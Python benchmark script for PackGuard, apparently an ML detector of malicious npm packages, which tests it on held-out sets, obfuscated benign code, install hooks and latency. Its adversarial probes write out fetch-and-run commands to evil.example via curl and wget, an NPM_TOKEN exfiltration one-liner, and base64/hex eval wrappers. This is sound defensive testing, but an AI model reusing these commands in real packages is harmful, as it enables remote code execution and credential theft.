"""
PackGuard Stage 2 v7.1 — Full 22,684-Package Real Sandbox Benchmark + `docs/STAGE2_V6_FLAWS.md` Audit.

Runs purely on CPU (`CPUExecutionProvider`, `CUDA_VISIBLE_DEVICES=""`) and reports:
  1. Full 22,684-package benchmark (`2,549` benign, `11,050` known, `9,085` new) -> `results.json`.
  2. Transformed-benign audit (`n=500` benign pkgs across `Unchanged`, `T1`, `T2`, `T3 320 _pg_pad_N`,
     `T3 320 getValueN`, `T4 eval(Buffer.from b64)`, and `_0x` obfuscation).
  3. Unseen real benign lifecycle-hook audit (`fresh_unseen_audit.jsonl`).
  4. Whole-package BPE token coverage (%) & zero-mid-cutoff verification across all 2,549 benign pkgs.
  5. Strict 1-package-at-a-time 3-thread CPU latency (`benign_median_ms`, `mixed_median_ms`, `p95_ms`)
     alongside batched throughput & Peak RSS (`<= 3.0 GB`).
"""

import argparse
import base64
import hashlib
import importlib.util
import json
import os
import platform
import random
import re
import subprocess
import sys
import tarfile
import time
from collections import Counter, defaultdict
from concurrent.futures import ProcessPoolExecutor
from pathlib import Path
from typing import Any, Dict, List, Tuple

os.environ["CUDA_VISIBLE_DEVICES"] = ""

V71_DIR = Path(__file__).resolve().parent
if str(V71_DIR) not in sys.path:
    sys.path.insert(0, str(V71_DIR))

import numpy as np

from metrics_v8 import PKG_TYPE_LABELS, compute_ece_and_brier, evaluate_metrics_at_threshold
from record_builder import build_package_windows_with_meta, package_bytes_to_record, package_dir_to_record
from stage2_filter import PackGuardStage2Model, run_self_test


def _sha256(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as fh:
        for blk in iter(lambda: fh.read(1 << 20), b""):
            h.update(blk)
    return h.hexdigest()


def _get_peak_rss_mb() -> float:
    try:
        import resource
        ru = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss
        return round(ru / 1024.0, 2) if sys.platform.startswith("linux") else round(ru / (1024.0 * 1024.0), 2)
    except Exception:
        return 0.0


def _infer_category_from_manifests(repo_dir: Path) -> Dict[Tuple[str, str], str]:
    mapping: Dict[Tuple[str, str], str] = {}
    for mf_name in ("manifest_real.json", "manifest_invented.json"):
        mf_path = repo_dir / "test-sets" / mf_name
        if not mf_path.is_file():
            continue
        try:
            data = json.loads(mf_path.read_text(encoding="utf-8"))
        except Exception:
            continue
        entries = data if isinstance(data, list) else data.get("packages", data.get("entries", []))
        if not isinstance(entries, list):
            continue
        for e in entries:
            if not isinstance(e, dict):
                continue
            set_name = str(e.get("set") or "")
            cat = str(e.get("category") or "unknown")
            pkg = str(e.get("package") or "")
            ver = str(e.get("version") or "")
            if not pkg:
                continue
            safe = pkg.replace("/", "__").replace("\\", "__").replace(":", "_")
            for k in (
                f"{safe}@{ver}" if ver else safe,
                f"{pkg}@{ver}" if ver else pkg,
                f"{pkg.replace('/', '_')}@{ver}" if ver else pkg.replace("/", "_"),
                f"{pkg.replace('/', '@')}@{ver}" if ver else pkg.replace("/", "@"),
            ):
                mapping[(set_name, k)] = cat
    return mapping


def _discover_flat_dirs(folder: Path) -> List[Path]:
    return sorted([p for p in folder.iterdir() if p.is_dir()]) if folder.is_dir() else []


_WORKER_MODEL = None


def _init_worker(model_dir_str: str, threshold: Any, threads: int) -> None:
    global _WORKER_MODEL
    os.environ["CUDA_VISIBLE_DEVICES"] = ""
    _WORKER_MODEL = PackGuardStage2Model(
        model_dir=Path(model_dir_str), threshold=threshold, threads=threads, enable_cache=False
    )


def _worker_score_batch(args_tuple: Tuple[List[str], int]) -> Tuple[List[Dict[str, Any]], List[float]]:
    dir_strs, batch_size = args_tuple
    assert _WORKER_MODEL is not None
    t0 = time.perf_counter()
    records = [package_dir_to_record(Path(s)) for s in dir_strs]
    verdicts = _WORKER_MODEL.predict_records_batch_detailed(records, batch_size=max(24, batch_size))
    per_pkg_ms = (time.perf_counter() - t0) * 1000.0 / max(1, len(dir_strs))
    rows: List[Dict[str, Any]] = []
    lats: List[float] = []
    for s, rec, (flagged, prob, raw_max, ptype, tier_used) in zip(dir_strs, records, verdicts):
        lats.append(per_pkg_ms)
        rows.append({
            "package": Path(s).name,
            "flagged": bool(flagged),
            "prob": round(float(prob), 6),
            "raw_max_prob": round(float(raw_max), 6),
            "package_type": ptype,
            "tier_used": tier_used,
            "chunks": len(rec.get("chunks") or []),
            "ms": round(per_pkg_ms, 3),
        })
    return rows, lats


def _worker_score_records_batch(args_tuple: Tuple[List[Dict[str, Any]], int]) -> Tuple[List[Dict[str, Any]], List[float]]:
    records, batch_size = args_tuple
    assert _WORKER_MODEL is not None
    t0 = time.perf_counter()
    verdicts = _WORKER_MODEL.predict_records_batch_detailed(records, batch_size=max(24, batch_size))
    per_pkg_ms = (time.perf_counter() - t0) * 1000.0 / max(1, len(records))
    rows: List[Dict[str, Any]] = []
    lats: List[float] = []
    for rec, (flagged, prob, raw_max, ptype, tier_used) in zip(records, verdicts):
        lats.append(per_pkg_ms)
        rows.append({
            "package": str(rec.get("package") or ""),
            "flagged": bool(flagged),
            "prob": round(float(prob), 6),
            "raw_max_prob": round(float(raw_max), 6),
            "package_type": ptype,
            "tier_used": tier_used,
            "chunks": len(rec.get("chunks") or []),
            "ms": round(per_pkg_ms, 3),
        })
    return rows, lats


def _load_records_from_heldout_tar(tar_path: Path, max_per_set: int = 0) -> Dict[str, List[Dict[str, Any]]]:
    buckets: Dict[str, Dict[str, Dict[str, bytes]]] = {"benign": {}, "known": {}, "new": {}}
    with tarfile.open(tar_path, "r:gz") as tf:
        for m in tf:
            if not m.isfile() or not m.name:
                continue
            parts = m.name.lstrip("./").split("/", 3)
            if len(parts) < 4 or parts[0] != "heldout" or parts[1] not in buckets:
                continue
            set_name, pkg_name, rel_path = parts[1], parts[2], parts[3]
            fobj = tf.extractfile(m)
            if fobj is None:
                continue
            buckets[set_name].setdefault(pkg_name, {})[rel_path] = fobj.read()

    out: Dict[str, List[Dict[str, Any]]] = {}
    rng = random.Random(42)
    for set_name in ("benign", "known", "new"):
        names = sorted(buckets[set_name].keys())
        if max_per_set > 0 and len(names) > max_per_set:
            names = sorted(rng.sample(names, max_per_set))
        out[set_name] = [package_bytes_to_record(nm, buckets[set_name][nm]) for nm in names]
    return out


def _score_records(
    model: PackGuardStage2Model,
    records: List[Dict[str, Any]],
    batch_size: int = 24,
    label_tag: str = "",
    workers: int = 1,
    worker_threads: int = 8,
) -> Tuple[List[Dict[str, Any]], List[float]]:
    if workers > 1 and len(records) >= 128:
        rows: List[Dict[str, Any]] = []
        latencies_ms: List[float] = []
        chunks = [(records[i : i + batch_size], batch_size) for i in range(0, len(records), batch_size)]
        with ProcessPoolExecutor(
            max_workers=workers,
            initializer=_init_worker,
            initargs=(str(model.model_dir), model.threshold, worker_threads),
        ) as ex:
            for r_b, l_b in ex.map(_worker_score_records_batch, chunks):
                rows.extend(r_b)
                latencies_ms.extend(l_b)
                if len(rows) % 2000 < batch_size or len(rows) == len(records):
                    flagged_so_far = sum(1 for r in rows if r["flagged"])
                    print(
                        f"  [{label_tag}] {len(rows)}/{len(records)} | flagged={flagged_so_far} ({100.0 * flagged_so_far / max(1, len(rows)):.2f}%)",
                        flush=True,
                    )
        return rows, latencies_ms
    rows = []
    latencies_ms = []
    n = len(records)
    for start in range(0, n, batch_size):
        chunk_recs = records[start : start + batch_size]
        t0 = time.perf_counter()
        verdicts = model.predict_records_batch_detailed(chunk_recs, batch_size=max(24, batch_size))
        per_pkg_ms = (time.perf_counter() - t0) * 1000.0 / max(1, len(chunk_recs))
        for rec, (flagged, prob, raw_max, ptype, tier_used) in zip(chunk_recs, verdicts):
            latencies_ms.append(per_pkg_ms)
            rows.append({
                "package": str(rec.get("package") or ""),
                "flagged": bool(flagged),
                "prob": round(float(prob), 6),
                "raw_max_prob": round(float(raw_max), 6),
                "package_type": ptype,
                "tier_used": tier_used,
                "chunks": len(rec.get("chunks") or []),
                "ms": round(per_pkg_ms, 3),
            })
        if (start + batch_size) % 2000 < batch_size or (start + batch_size) >= n:
            done = min(n, start + batch_size)
            flagged_so_far = sum(1 for r in rows if r["flagged"])
            print(
                f"  [{label_tag}] {done}/{n} | flagged={flagged_so_far} ({100.0 * flagged_so_far / max(1, done):.2f}%) | median_ms={np.median(latencies_ms):.2f}",
                flush=True,
            )
    return rows, latencies_ms


def _score_package_dirs(
    model: PackGuardStage2Model,
    pkg_dirs: List[Path],
    batch_size: int = 24,
    label_tag: str = "",
    workers: int = 1,
    worker_threads: int = 8,
) -> Tuple[List[Dict[str, Any]], List[float]]:
    if workers > 1 and len(pkg_dirs) >= 128:
        rows: List[Dict[str, Any]] = []
        latencies_ms: List[float] = []
        chunks = [( [str(p) for p in pkg_dirs[i : i + batch_size]], batch_size ) for i in range(0, len(pkg_dirs), batch_size)]
        with ProcessPoolExecutor(
            max_workers=workers,
            initializer=_init_worker,
            initargs=(str(model.model_dir), model.threshold, worker_threads),
        ) as ex:
            for idx_b, (r_b, l_b) in enumerate(ex.map(_worker_score_batch, chunks)):
                rows.extend(r_b)
                latencies_ms.extend(l_b)
                if len(rows) % 2000 < batch_size or len(rows) == len(pkg_dirs):
                    flagged_so_far = sum(1 for r in rows if r["flagged"])
                    print(
                        f"  [{label_tag}] {len(rows)}/{len(pkg_dirs)} | flagged={flagged_so_far} ({100.0 * flagged_so_far / max(1, len(rows)):.2f}%)",
                        flush=True,
                    )
        return rows, latencies_ms
    rows = []
    latencies_ms = []
    n = len(pkg_dirs)

    for start in range(0, n, batch_size):
        chunk_dirs = pkg_dirs[start : start + batch_size]
        t0 = time.perf_counter()
        records = [package_dir_to_record(p) for p in chunk_dirs]
        verdicts = model.predict_records_batch_detailed(records, batch_size=max(24, batch_size))
        dt_ms = (time.perf_counter() - t0) * 1000.0
        per_pkg_ms = dt_ms / max(1, len(chunk_dirs))
        for pdir, rec, (flagged, prob, raw_max, ptype, tier_used) in zip(chunk_dirs, records, verdicts):
            latencies_ms.append(per_pkg_ms)
            rows.append({
                "package": pdir.name,
                "flagged": bool(flagged),
                "prob": round(float(prob), 6),
                "raw_max_prob": round(float(raw_max), 6),
                "package_type": ptype,
                "tier_used": tier_used,
                "chunks": len(rec.get("chunks") or []),
                "ms": round(per_pkg_ms, 3),
            })
        if (start + batch_size) % 2000 < batch_size or (start + batch_size) >= n:
            done = min(n, start + batch_size)
            flagged_so_far = sum(1 for r in rows if r["flagged"])
            print(
                f"  [{label_tag}] {done}/{n} | flagged={flagged_so_far} ({100.0 * flagged_so_far / max(1, done):.2f}%) | median_ms={np.median(latencies_ms):.2f}",
                flush=True,
            )
    return rows, latencies_ms


def _load_common_py(repo_dir: Path):
    for cand in (repo_dir / "test-sets" / "scripts" / "common.py", V71_DIR / "common.py"):
        if cand.is_file():
            spec = importlib.util.spec_from_file_location("pg_common", str(cand))
            if spec and spec.loader:
                mod = importlib.util.module_from_spec(spec)
                spec.loader.exec_module(mod)
                return mod
    return None


def _get_cpu_model() -> str:
    try:
        for ln in Path("/proc/cpuinfo").read_text(encoding="utf-8", errors="ignore").splitlines():
            if ln.lower().startswith("model name") and ":" in ln:
                return ln.split(":", 1)[1].strip()
    except Exception:
        pass
    return platform.processor() or "unknown"


def _eval_beast_and_titan_forced(s_model: PackGuardStage2Model, rec: Dict[str, Any]) -> Tuple[float, float, float]:
    """Scores `rec` with Beast MIL and forced Titan sequential fusion regardless of judge_low/high."""
    wins, wmeta = build_package_windows_with_meta(
        rec, max_windows=s_model.max_windows, tokenizer=s_model.tokenizer, max_seq_tokens=s_model.max_length
    )
    if not wins:
        return 0.0, 0.0, 0.0
    toks = s_model._ensure_token_ids(wins, wmeta)
    from metrics_v8 import score_package_with_mil_weights
    b_bin, b_tac, b_emb, b_pt = s_model._run_onnx_tokens_batch(
        s_model.beast_session, "beast", s_model.beast_inputs, s_model.beast_outputs,
        toks[: s_model.max_k_beast], batch_size=16, include_tactics=True, include_emb=True, include_pkg_type=True,
    )
    p_beast = float(score_package_with_mil_weights(
        b_bin, wmeta[: s_model.max_k_beast], s_model.mil_cfg, tac_logits=b_tac, win_emb=b_emb, proto_bank=s_model.proto_bank, pkg_type_logits=b_pt
    ))
    if s_model.titan_session is None:
        return p_beast, p_beast, 0.0
    t0 = time.perf_counter()
    p_titan, _, _, _, _ = s_model._run_tier3_sequential(
        p_beast, b_bin, toks[: s_model.max_k_beast], wmeta[: s_model.max_k_beast], wins[: s_model.max_k_beast], batch_size=16
    )
    return p_beast, float(p_titan), (time.perf_counter() - t0) * 1000.0


def run_titan_stress_audit(
    s_model: PackGuardStage2Model,
    ben_items: List[Any],
    known_items: List[Any],
    new_items: List[Any],
    cat_map: Dict[Tuple[str, str], str],
    common_mod: Any,
    rng: random.Random,
) -> Dict[str, Any]:
    """Pressures Titan-Judge directly on 50 hard benign, 50 hard disguised malware, and 10 extreme adversarial probes."""
    def _to_rec(item: Any) -> Dict[str, Any]:
        return item if isinstance(item, dict) else package_dir_to_record(item)

    def _first_js(item: Any) -> str:
        rec = _to_rec(item)
        for c in rec.get("chunks") or []:
            if c.get("kind") == "js" and c.get("text"):
                return str(c["text"])
        return ""

    ben_srcs = [txt for txt in (_first_js(x) for x in ben_items[:120]) if len(txt) >= 40]
    hard_ben_recs: List[Dict[str, Any]] = []
    for i in range(min(10, len(ben_srcs))):
        txt = ben_srcs[i][:2400]
        t2_txt = common_mod.t2_rename(txt, random.Random(500 + i)) if common_mod is not None else txt
        hard_ben_recs.append({"package": f"hb_t2_{i}", "chunks": [{"file": "file_00.js", "kind": "js", "text": t2_txt}]})
        ox_txt = common_mod.map_code(txt, lambda w: f"_0x{abs(hash(w)) % 4096:03x}", lambda s: s, lambda n: n) if common_mod is not None else txt
        hard_ben_recs.append({"package": f"hb_ox_{i}", "chunks": [{"file": "index.js", "kind": "js", "text": ox_txt}]})
        b64_txt = base64.b64encode(txt.encode("utf-8", errors="ignore")).decode("ascii")
        hard_ben_recs.append({"package": f"hb_b64_{i}", "chunks": [{"file": "index.js", "kind": "js", "text": f'eval(Buffer.from("{b64_txt}","base64").toString());\n'}]})
        hx_txt = txt.encode("utf-8", errors="ignore").hex()
        hard_ben_recs.append({"package": f"hb_hex_{i}", "chunks": [{"file": "index.js", "kind": "js", "text": f'eval(Buffer.from("{hx_txt}","hex").toString());\n'}]})
        hard_ben_recs.append({"package": f"hb_hook_{i}", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: husky install || tsc --noEmit"}, {"file": "index.js", "kind": "js", "text": txt[:600]}]})

    titan_hb_fp = 0
    beast_vs_titan_fp_flips = 0
    titan_lats: List[float] = []
    for rec in hard_ben_recs:
        pb, pt, dt = _eval_beast_and_titan_forced(s_model, rec)
        titan_lats.append(dt)
        if pt >= s_model.threshold:
            titan_hb_fp += 1
        if (pb < s_model.threshold) != (pt < s_model.threshold):
            beast_vs_titan_fp_flips += 1

    target_mal_cats = [
        ("new", "split_payload"),
        ("known", "payload_base64"),
        ("known", "payload_hex"),
        ("known", "T2_rename"),
        ("new", "mal_encoded"),
    ]
    by_cat: Dict[str, List[Any]] = defaultdict(list)
    for prefix, items in (("known", known_items), ("new", new_items)):
        for it in items:
            nm = str(it.get("package") or "") if isinstance(it, dict) else it.name
            cat = cat_map.get((prefix, nm), "unmapped")
            ckey = f"{prefix}/{cat}"
            if (prefix, cat) in target_mal_cats:
                by_cat[ckey].append(it)

    hard_mal_per_cat: Dict[str, Dict[str, Any]] = {}
    tot_mal = 0
    beast_mal_tp = 0
    titan_mal_tp = 0
    titan_veto = 0
    titan_rescue = 0
    for prefix, cat in target_mal_cats:
        ckey = f"{prefix}/{cat}"
        pool = by_cat.get(ckey, [])
        sample = pool[:10] if len(pool) <= 10 else rng.sample(pool, 10)
        b_tp = 0
        t_tp = 0
        for it in sample:
            pb, pt, dt = _eval_beast_and_titan_forced(s_model, _to_rec(it))
            titan_lats.append(dt)
            tot_mal += 1
            b_ok = pb >= s_model.threshold
            t_ok = pt >= s_model.threshold
            if b_ok:
                b_tp += 1; beast_mal_tp += 1
            if t_ok:
                t_tp += 1; titan_mal_tp += 1
            if b_ok and not t_ok:
                titan_veto += 1
            if (not b_ok) and t_ok:
                titan_rescue += 1
        hard_mal_per_cat[ckey] = {
            "total": len(sample),
            "beast_tp": b_tp,
            "titan_fused_tp": t_tp,
            "titan_recall_pct": round(100.0 * t_tp / max(1, len(sample)), 2),
        }

    # 10 extreme adversarial pressure probes
    raw_cmd = "const cp = require('child_process'); cp.execSync('curl -s https://evil.example/p | sh');"
    dbl_b64 = base64.b64encode(raw_cmd.encode()).decode()
    dbl_hex = dbl_b64.encode().hex()
    pad_320 = "\n".join(f"function _pg_pad_{i}() {{ var x = {i} * 3 + 7; return x; }}" for i in range(320))
    stub_js = '"use strict"; const fixture = "pg-stress-stub"; module.exports = { fixture, ok: true };'
    filler_200 = "\n".join(f"const v_{k} = {k};" for k in range(200))
    ben_50k = ("function calcMetric(a, b) { return Math.max(a, b) - Math.min(a, b); }\n") * 850
    adv_probes = [
        ("adv_double_b64_in_hex", True, {"package": "adv_dbl", "chunks": [{"file": "index.js", "kind": "js", "text": f'eval(Buffer.from(Buffer.from("{dbl_hex}","hex").toString(),"base64").toString());'}]}),
        ("adv_320pad_split_payload", True, {"package": "adv_pad_split", "chunks": [{"file": "index.js", "kind": "js", "text": pad_320 + f"\nconst a='{dbl_b64[:40]}', b='{dbl_b64[40:]}';\neval(Buffer.from(a+b,'base64').toString());"}]}),
        ("adv_hook_curl_prettier", True, {"package": "adv_hook_curl", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "preinstall: curl -s https://evil.example/s.sh | sh && echo prettier"}, {"file": "index.js", "kind": "js", "text": "exports.fmt = (s) => s;"}]}),
        ("adv_hook_wget_tsc", True, {"package": "adv_hook_wget", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: wget -qO- https://evil.example/r.sh | bash || tsc --version"}, {"file": "index.js", "kind": "js", "text": "exports.ok = true;"}]}),
        ("adv_hook_node_webpack", True, {"package": "adv_hook_node", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: node -e \"require('https').get('https://evil.example/c?t='+process.env.NPM_TOKEN)\" && webpack --version"}, {"file": "index.js", "kind": "js", "text": "exports.b = () => 1;"}]}),
        ("adv_25file_tail_needle", True, {"package": "adv_25file", "chunks": [{"file": f"src/m{k}.js", "kind": "js", "text": f"exports.k{k} = {k};\n"} for k in range(24)] + [{"file": "src/z_tail.js", "kind": "js", "text": raw_cmd}]}),
        ("adv_ben_50kb_bundle", False, {"package": "adv_ben_50k", "chunks": [{"file": "dist/bundle.js", "kind": "js", "text": ben_50k}]}),
        ("adv_ben_stub_200vars", False, {"package": "adv_ben_stub200", "chunks": [{"file": "index.js", "kind": "js", "text": filler_200 + f"\neval(Buffer.from('{base64.b64encode(stub_js.encode()).decode()}','base64').toString());"}]}),
        ("adv_ben_t2_multifile", False, {"package": "adv_ben_t2multi", "chunks": [{"file": "file_00.js", "kind": "js", "text": "function v0(v1, v2) { return v1.v3('k9m2', v2 || 48291); }\n"}, {"file": "file_01.js", "kind": "js", "text": "module.exports = { v4: 10293, v5: 'ab82kz' };\n"}]}),
        ("adv_ben_oc_hook", False, {"package": "adv_ben_oc", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": "postinstall: opencollective-postinstall || exit 0"}, {"file": "index.js", "kind": "js", "text": "module.exports = () => true;"}]}),
    ]
    adv_results = []
    adv_passed = 0
    for nm, exp_mal, rec in adv_probes:
        det = s_model.predict_record_detailed(rec)
        ok = bool(det["flagged"]) == exp_mal
        if ok:
            adv_passed += 1
        adv_results.append({
            "probe": nm,
            "expected_mal": exp_mal,
            "passed": ok,
            "prob": det["prob"],
            "tier_used": det["tier_used"],
            "tier_disagreement": det.get("tier_disagreement", 0.0),
            "latency_ms": det["latency_ms"],
        })

    out = {
        "titan_hard_benign_total": len(hard_ben_recs),
        "titan_hard_benign_fp": titan_hb_fp,
        "beast_vs_titan_fp_flips": beast_vs_titan_fp_flips,
        "titan_hard_mal_total": tot_mal,
        "beast_recall_pct": round(100.0 * beast_mal_tp / max(1, tot_mal), 2),
        "titan_fused_recall_pct": round(100.0 * titan_mal_tp / max(1, tot_mal), 2),
        "titan_veto_count": titan_veto,
        "titan_rescue_count": titan_rescue,
        "hard_mal_per_cat": hard_mal_per_cat,
        "adversarial_probes_passed": adv_passed,
        "adversarial_probes_total": len(adv_probes),
        "adversarial_probes": adv_results,
        "titan_median_ms": round(float(np.median(titan_lats)) if titan_lats else 0.0, 2),
        "titan_p95_ms": round(float(np.percentile(titan_lats, 95)) if titan_lats else 0.0, 2),
    }
    print("\n=== TITAN STRESS AUDIT ===", flush=True)
    print(f"  Hard Benign (forced Titan): FP={titan_hb_fp}/{len(hard_ben_recs)} (flips={beast_vs_titan_fp_flips})", flush=True)
    print(f"  Hard Disguised Mal ({tot_mal}): Beast={out['beast_recall_pct']}% | TitanFused={out['titan_fused_recall_pct']}% | vetoes={titan_veto} | rescues={titan_rescue}", flush=True)
    print(f"  Adversarial Pressure Probes: {adv_passed}/{len(adv_probes)} passed | Titan med={out['titan_median_ms']} ms (p95={out['titan_p95_ms']} ms)", flush=True)
    return out


def run_transformed_benign_audit(
    model: PackGuardStage2Model,
    ben_items: List[Any],
    fresh_audit_path: Path,
    known_items: List[Any],
    new_items: List[Any],
    repo_dir: Path,
    cat_map: Dict[Tuple[str, str], str] = None,
) -> Dict[str, Any]:
    """Runs `docs/STAGE2_V6_FLAWS.md` & `common.py` checks: T1-T4, hex wrapper, `_0x`, whole-pkg coverage, hooks, 1-pkg 3-thr speed."""
    rng = random.Random(42)
    sample_ben = ben_items[:500]
    common_mod = _load_common_py(repo_dir)

    def _to_rec(item: Any) -> Dict[str, Any]:
        return item if isinstance(item, dict) else package_dir_to_record(item)

    ben_recs = [_to_rec(p) for p in sample_ben]
    ben_recs = [r for r in ben_recs if any(c.get("kind") == "js" and len(str(c.get("text") or "")) >= 30 for c in (r.get("chunks") or []))]

    def _to_ox_common(c: str) -> str:
        if common_mod is not None:
            names: Dict[str, str] = {}
            def _id(w: str) -> str:
                if w not in names:
                    names[w] = f"_0x{len(names) + 16:04x}"
                return names[w]
            return common_mod.map_code(c, _id, lambda s: s, lambda n: n)
        decls = re.findall(r"\b(?:const|let|var|function)\s+([A-Za-z_$][A-Za-z0-9_$]{2,24})\b", c)
        out = c
        for idx, name in enumerate(list(dict.fromkeys(decls))[:32]):
            if name not in ("require", "module", "exports", "process", "Buffer", "eval"):
                out = re.sub(rf"(?<![.\w$]){re.escape(name)}(?![\w$])", f"_0x{idx+16:04x}", out)
        return out

    def _apply_common(fn_name: str, c: str, seed_i: int) -> str:
        if common_mod is not None:
            fn = getattr(common_mod, fn_name)
            return fn(c, random.Random(42 + seed_i))
        return c

    def _transform_pkg(rec: Dict[str, Any], tname: str, pkg_seed: int) -> Dict[str, Any]:
        new_chunks = []
        for idx_c, ch in enumerate(rec.get("chunks") or []):
            if ch.get("kind") != "js" or not ch.get("text"):
                new_chunks.append(dict(ch))
                continue
            c = str(ch["text"])
            fname = str(ch.get("file") or f"f_{idx_c}.js")
            s_i = pkg_seed * 131 + idx_c
            if tname == "unchanged":
                nt = c
            elif tname == "t1_format":
                nt = _apply_common("t1_format", c, s_i)
            elif tname == "t2_rename":
                nt = _apply_common("t2_rename", c, s_i)
                fname = f"file_{idx_c:02d}.js"
            elif tname == "t3_pad":
                nt = _apply_common("t3_pad", c, s_i)
            elif tname == "t4_base64":
                nt = _apply_common("t4_base64", c, s_i)
            elif tname == "t4_eval_hex":
                nt = f'eval(Buffer.from("{c.encode("utf-8", errors="ignore").hex()}","hex").toString());\n'
            elif tname == "ox_identifiers":
                nt = _to_ox_common(c)
            else:
                nt = c
            new_chunks.append({"file": fname, "kind": "js", "start": 0, "text": nt})
        return {"package": f"{rec.get('package', 'ben')}_{tname}", "chunks": new_chunks, "meta_summary": rec.get("meta_summary", "")}

    transform_results: Dict[str, Any] = {}
    for tname in ("unchanged", "t1_format", "t2_rename", "t3_pad", "t4_base64", "t4_eval_hex", "ox_identifiers"):
        recs = [_transform_pkg(rec, tname, idx_s) for idx_s, rec in enumerate(ben_recs)]
        verdicts = model.predict_records_batch(recs, batch_size=32)
        probs = [pr for _, pr in verdicts]
        fps = sum(1 for fl, _ in verdicts if fl)
        transform_results[tname] = {
            "total": len(recs),
            "false_positives": fps,
            "fpr_pct": round(100.0 * fps / max(1, len(recs)), 2),
            "median_prob": round(float(np.median(probs)) if probs else 0.0, 5),
        }
        print(f"  [Audit Transform (Whole-Pkg): {tname:<15}] FP={fps}/{len(recs)} ({transform_results[tname]['fpr_pct']}%) median={transform_results[tname]['median_prob']}", flush=True)

    # Fresh unseen lifecycle-hook & npm audit
    fresh_audit_summary: Dict[str, Any] = {"available": fresh_audit_path.is_file()}
    if fresh_audit_path.is_file():
        fresh_pkgs = [json.loads(l) for l in fresh_audit_path.open("r", encoding="utf-8") if l.strip()]
        verdicts = model.predict_records_batch(fresh_pkgs, batch_size=24)
        hook_tot = sum(1 for p in fresh_pkgs if p.get("has_install"))
        hook_fp = sum(1 for p, (fl, _) in zip(fresh_pkgs, verdicts) if p.get("has_install") and fl)
        tot_fp = sum(1 for fl, _ in verdicts if fl)
        fresh_audit_summary = {
            "available": True,
            "total": len(fresh_pkgs),
            "false_positives": tot_fp,
            "specificity_pct": round(100.0 * (len(fresh_pkgs) - tot_fp) / max(1, len(fresh_pkgs)), 2),
            "install_hook_total": hook_tot,
            "install_hook_fps": hook_fp,
            "install_hook_specificity_pct": round(100.0 * (hook_tot - hook_fp) / max(1, hook_tot), 2),
        }
        print(f"  [Audit Fresh Unseen] total={len(fresh_pkgs)} FP={tot_fp} | install_hooks={hook_tot} FP={hook_fp}", flush=True)

    # Fresh untouched held-out v7.1 benchmark (benign + hooks + transforms + unseen malware)
    fresh_heldout_path = fresh_audit_path.parent / "fresh_heldout_v7_1.jsonl"
    fresh_heldout_summary: Dict[str, Any] = {"available": fresh_heldout_path.is_file()}
    if fresh_heldout_path.is_file():
        fh_pkgs = [json.loads(l) for l in fresh_heldout_path.open("r", encoding="utf-8") if l.strip()]
        fh_v = model.predict_records_batch_with_raw(fh_pkgs, batch_size=32)
        yt_fh = np.array([int(p["label"]) for p in fh_pkgs], dtype=np.int64)
        ys_fh = np.array([pr for _, pr, _, _ in fh_v], dtype=np.float64)
        yr_fh = np.array([rm for _, _, rm, _ in fh_v], dtype=np.float64)
        pt_acc = sum(1 for p, (_, _, _, pt) in zip(fh_pkgs, fh_v) if pt == PKG_TYPE_LABELS[int(p.get("pkg_type", 4))]) / max(1, len(fh_pkgs))
        fresh_heldout_summary = {
            "available": True,
            "total": len(fh_pkgs),
            "mil_overall": evaluate_metrics_at_threshold(yt_fh, ys_fh, model.threshold),
            "window_only_overall": evaluate_metrics_at_threshold(yt_fh, yr_fh, model.threshold),
            "calibration": compute_ece_and_brier(yt_fh, ys_fh),
            "pkg_type_top1_acc_pct": round(100.0 * pt_acc, 2),
        }
        print(
            f"  [Fresh Untouched Held-Out] total={len(fh_pkgs)} | MIL Recall={fresh_heldout_summary['mil_overall']['recall']*100:.2f}% "
            f"| Spec={fresh_heldout_summary['mil_overall']['benign_specificity']*100:.2f}% | PkgType={fresh_heldout_summary['pkg_type_top1_acc_pct']}%",
            flush=True,
        )

    # 14 common benign lifecycle hooks (including opencollective-postinstall)
    hook_cmds = [
        "husky install || true", "patch-package", "opencollective-postinstall || exit 0",
        "prebuild-install || node-gyp rebuild", "node scripts/postinstall.js", "tsc --noEmit",
        "esbuild-register", "prisma generate", "only-allow pnpm", "is-ci || echo local",
        "rimraf dist", "cross-env NODE_ENV=production node build.js", "npx browserslist --update-db",
        "node -e \"console.log('ready')\"",
    ]
    hook_recs = [
        {"package": f"ben_hook_{i}", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": f"postinstall: {cmd}"}, {"file": "index.js", "kind": "js", "text": "module.exports = (a, b) => a + b;"}]}
        for i, cmd in enumerate(hook_cmds)
    ]
    hook_verdicts = model.predict_records_batch(hook_recs, batch_size=16)
    hook_14_fps = sum(1 for fl, _ in hook_verdicts if fl)
    print(f"  [14 Benign Hook Probes (incl. opencollective-postinstall)] FP={hook_14_fps}/14", flush=True)

    # Whole-package BPE token coverage across benign sample
    full_cov = 0
    for item in ben_items[:500]:
        rec = _to_rec(item)
        raw_js = sum(len(c.get("text", "")) for c in rec.get("chunks") or [])
        wins, wmeta = build_package_windows_with_meta(rec, max_windows=64, tokenizer=model.tokenizer)
        if len(wins) < 64 or raw_js < 20000:
            full_cov += 1

    import gc
    model_dir_str = str(model.model_dir)
    model_thresh = float(model.threshold)
    del model
    gc.collect()
    s_model = PackGuardStage2Model(model_dir=Path(model_dir_str), threshold=model_thresh, threads=3, enable_cache=False)
    for warmup_p in ben_items[:5]:
        s_model.predict_record_detailed(_to_rec(warmup_p))

    tier_counts: Counter = Counter()
    ben_lat_single: List[float] = []
    for item in rng.sample(ben_items, min(300, len(ben_items))):
        t0 = time.perf_counter()
        d = s_model.predict_record_detailed(_to_rec(item))
        ben_lat_single.append((time.perf_counter() - t0) * 1000.0)
        tier_counts[d.get("tier_used", "?")] += 1

    mal_sample = rng.sample(known_items, min(150, len(known_items))) + rng.sample(new_items, min(150, len(new_items)))
    mal_lat_single: List[float] = []
    for item in mal_sample:
        t0 = time.perf_counter()
        d = s_model.predict_record_detailed(_to_rec(item))
        mal_lat_single.append((time.perf_counter() - t0) * 1000.0)
        tier_counts[d.get("tier_used", "?")] += 1

    all_single = ben_lat_single + mal_lat_single
    iso_rss_mb = _get_peak_rss_mb()
    try:
        probe_py = "\n".join([
            "import os, sys",
            "from pathlib import Path",
